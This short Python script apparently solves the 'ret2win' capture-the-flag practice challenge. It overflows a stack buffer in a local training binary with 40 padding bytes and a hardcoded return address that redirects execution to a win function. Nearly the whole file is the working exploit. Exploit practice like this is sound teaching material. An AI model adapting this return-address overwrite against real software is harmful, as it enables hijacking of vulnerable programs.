import subprocess

proc = subprocess.Popen(['./ret2win'], stdin=subprocess.PIPE, stdout=subprocess.PIPE)
print(proc.stdout.read1().decode())

def long(v):
    return v.to_bytes(length=8, byteorder='little')

payload = b'A' * 40
payload += long(0x400757)

proc.stdin.write(payload)
proc.stdin.flush()

for line in proc.stdout:
    print(line.decode())

status = proc.wait()
proc.stdin.close()

print(status)

